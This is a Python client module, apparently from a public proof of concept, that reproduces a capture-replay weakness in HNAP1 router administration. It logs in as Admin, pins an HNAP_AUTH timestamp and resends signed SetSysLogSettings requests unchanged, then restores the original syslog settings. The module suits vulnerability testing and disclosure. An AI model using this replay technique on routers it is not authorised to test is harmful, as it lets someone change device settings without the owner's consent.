"""Minimal HNAP1 client for the public capture-replay PoC."""

import hashlib
import hmac
import os
import time

import requests

HOST = os.environ.get("HNAP_HOST", "")
PASSWORD = os.environ.get("HNAP_PWD")
URL = f"http://{HOST}/HNAP1/" if HOST else ""
NAMESPACE = "http://purenetworks.com/HNAP1"
REQUEST_GAP = 2
TIMEOUT = 10

# All requests use the same accepted timestamp. A smaller value could be
# rejected by the same monotonic watermark mechanism after the first request.
PINNED_TIMESTAMP = "1000000000"


class HnapError(Exception):
    """The test could not reach a valid vulnerability conclusion."""


def hmac_md5(key, message):
    return hmac.new(
        key.encode("latin-1"),
        message.encode("latin-1"),
        hashlib.md5,
    ).hexdigest().upper()


def xml_value(text, tag):
    opening = f"<{tag}>"
    closing = f"</{tag}>"
    start = text.find(opening)
    end = text.find(closing, start + len(opening))
    if start < 0 or end < 0:
        raise HnapError(f"Missing XML element: {tag}")
    return text[start + len(opening):end]


def soap_body(action, params=None):
    # PoC parameters are fixed literals, not untrusted XML input.
    inner = "".join(
        f"<{key}>{value}</{key}>" for key, value in (params or {}).items()
    )
    return (
        '<?xml version="1.0"?>'
        '<soap:Envelope '
        'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
        f'<soap:Body><{action} xmlns="{NAMESPACE}/">'
        f"{inner}</{action}></soap:Body></soap:Envelope>"
    ).encode("utf-8")


def login():
    login_action = f'"{NAMESPACE}/Login"'
    headers = {
        "Content-Type": "text/xml; charset=utf-8",
        "SOAPAction": login_action,
    }
    challenge_body = soap_body("Login", {
        "Action": "request",
        "Username": "Admin",
        "LoginPassword": "",
        "Captcha": "",
    })
    try:
        response = requests.post(
            URL, headers=headers, data=challenge_body, timeout=TIMEOUT
        )
        challenge = xml_value(response.text, "Challenge")
        uid = xml_value(response.text, "Cookie")
        public_key = xml_value(response.text, "PublicKey")
    except requests.RequestException as error:
        raise HnapError(f"HNAP challenge request failed: {error}") from error

    private_key = hmac_md5(public_key + PASSWORD, challenge)
    login_password = hmac_md5(private_key, challenge)
    headers["HNAP_AUTH"] = (
        f"{hmac_md5(private_key, PINNED_TIMESTAMP + login_action)} "
        f"{PINNED_TIMESTAMP}"
    )
    headers["Cookie"] = f"uid={uid}"
    login_body = soap_body("Login", {
        "Action": "login",
        "Username": "Admin",
        "LoginPassword": login_password,
        "Captcha": "",
    })
    time.sleep(REQUEST_GAP)
    try:
        response = requests.post(
            URL, headers=headers, data=login_body, timeout=TIMEOUT
        )
    except requests.RequestException as error:
        raise HnapError(f"HNAP login request failed: {error}") from error
    if response.status_code != 200 or "success" not in response.text.lower():
        raise HnapError(
            f"HNAP login failed: HTTP {response.status_code}; "
            "check credentials, device readiness, and login_antihacker state"
        )
    return private_key, uid


def action_headers(private_key, uid, action):
    soap_action = f'"{NAMESPACE}/{action}"'
    auth = hmac_md5(private_key, PINNED_TIMESTAMP + soap_action)
    return {
        "Content-Type": "text/xml; charset=utf-8",
        "SOAPAction": soap_action,
        "HNAP_AUTH": f"{auth} {PINNED_TIMESTAMP}",
        "Cookie": f"uid={uid}",
    }


def send_action(private_key, uid, action, params=None):
    headers = action_headers(private_key, uid, action)
    body = soap_body(action, params)
    time.sleep(REQUEST_GAP)
    try:
        response = requests.post(
            URL, headers=headers, data=body, timeout=TIMEOUT
        )
    except requests.RequestException as error:
        raise HnapError(f"{action} request failed: {error}") from error
    try:
        result = xml_value(response.text, f"{action}Result")
    except HnapError:
        result = "(none)"
    return response, result


def replay_action(headers, body):
    """Resend identical application headers and body; never recalculate HMAC."""
    time.sleep(REQUEST_GAP)
    try:
        response = requests.post(
            URL, headers=headers, data=body, timeout=TIMEOUT
        )
    except requests.RequestException as error:
        raise HnapError(f"Replay request failed: {error}") from error
    try:
        result = xml_value(response.text, "SetSysLogSettingsResult")
    except HnapError:
        result = "(none)"
    return response, result


def restore_syslog(private_key, uid, original):
    params = {"SysLog": original["SysLog"], "IPAddress": original["IPAddress"]}
    response, result = send_action(
        private_key, uid, "SetSysLogSettings", params
    )
    if response.status_code != 200 or result.upper() != "OK":
        raise HnapError(
            f"Restore request was not accepted: HTTP {response.status_code}, "
            f"Result={result}"
        )
    response, result = send_action(private_key, uid, "GetSysLogSettings")
    restored = {
        "SysLog": xml_value(response.text, "SysLog"),
        "IPAddress": xml_value(response.text, "IPAddress"),
    }
    if response.status_code != 200 or result.upper() != "OK" or restored != original:
        raise HnapError(
            f"Restore read-back did not match the original settings: {restored}"
        )
